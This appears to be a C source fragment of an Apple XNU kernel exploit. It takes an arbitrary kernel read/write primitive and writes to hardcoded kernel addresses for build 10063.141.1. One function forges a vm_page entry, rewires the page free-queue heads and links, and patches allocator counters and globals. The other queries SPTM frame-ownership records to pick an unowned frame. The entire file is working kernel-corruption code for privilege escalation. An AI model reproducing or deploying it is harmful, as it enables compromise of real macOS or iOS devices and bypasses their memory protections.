/* Finite non-array vm_page producer; XNU10063.141.1 layout and target words.
 * Ownership is queried from the actual SPTM export, independently from an
 * inflight result. AVAILABLE kind0 is not an XNU-owned frame kind. */
#include <stdint.h>
typedef uint64_t U;
typedef struct {int(*read)(U,unsigned,U*);int(*write)(U,unsigned,U);} API;
#define B UINT64_C(0xfffffe0000000000)
#define R(p,n,v) do{if(api->read((p),(n),&(v)))return 1;}while(0)
#define W(p,n,v) do{if(api->write((p),(n),(v)))return 1;}while(0)
int same_domain_page_publish(API*api,U page,U ppnum){
 U begin,end,colors,lo,limit,secluded,target;
 R(B+0x79d88e0,8,begin);R(B+0xab81af0,8,end);
 if(page< B || (page&63) || (page>=begin&&page<end) || ppnum>UINT32_MAX)return 2;
 W(B+0xab5ddf8,4,0);W(B+0xab5de00,8,B+0xab5de00);W(B+0xab5de08,8,B+0xab5de00);
 for(unsigned i=0;i<128;i++){U q=B+0xab5de40+(U)i*64;U packed=(uint32_t)((q-B)>>6);W(q,4,packed);W(q+4,4,packed);}
 for(unsigned i=0;i<48;i+=8)W(page+i,8,i==24?UINT64_MAX:i==40?UINT64_C(1)<<32:0);
 W(page+48,4,ppnum);
 R(B+0xaba0fbc,4,lo);R(B+0xab5dbc4,4,limit);R(B+0xaba0bf0,4,secluded);R(B+0xaba0bec,4,target);
 if(lo<limit||secluded<target)return 2;
 U mask,count,q,self,p,tail;R(B+0xab60ef0,4,mask);q=B+0xab5de40+(ppnum&mask)*64;
 self=(uint32_t)((q-B)>>6);p=(uint32_t)((page-B)>>6);
 W(page+36,4,0x30000);R(B+0xaba0fa4,4,count);W(B+0xaba0fa4,4,count+1);
 R(q+4,4,tail);if(tail!=self)return 2;
 W(q,4,p);W(page,4,self);W(page+4,4,self);W(q+4,4,p);
 /* vm_page_set_colors consumes the explicit colors=1 boot argument. */
 R(B+0x7ad5568,8,colors);U ch,at=colors+0x6c;const char text[]="wqsize=48 colors=1";
 for(unsigned i=0;i<sizeof(text);i++){R(at+i,1,ch);if(ch!=(unsigned char)text[i])return 2;}
 W(B+0xab814e8,4,1);W(B+0xab60ef0,4,0);W(B+0xab5dbe4,4,4);return 0;
}
int same_domain_dense_queries(API*api,U physical,U output,U*inflight_status,U*last_status){
 U ready,begin,end,dense,record,kind,pending;
 R(B+0x7ad6468,1,ready);if(!ready)return 2;
 R(B+0x7ad6480,8,begin);R(B+0x7ad6488,8,end);R(B+0x7ad64a8,8,dense);
 if(physical<begin||physical>=end)return 2;record=dense+((physical-begin)>>14)*16;
 R(record,2,pending);*inflight_status=0;W(output,1,pending!=0);
 R(record+2,1,kind);
 /* This case selects an actual AVAILABLE kind0 frame; the target has
  * neither a matching mapped-kind bit nor the special kind23 case. */
 if(kind!=0)return 2;
 *last_status=4;return 0;
}
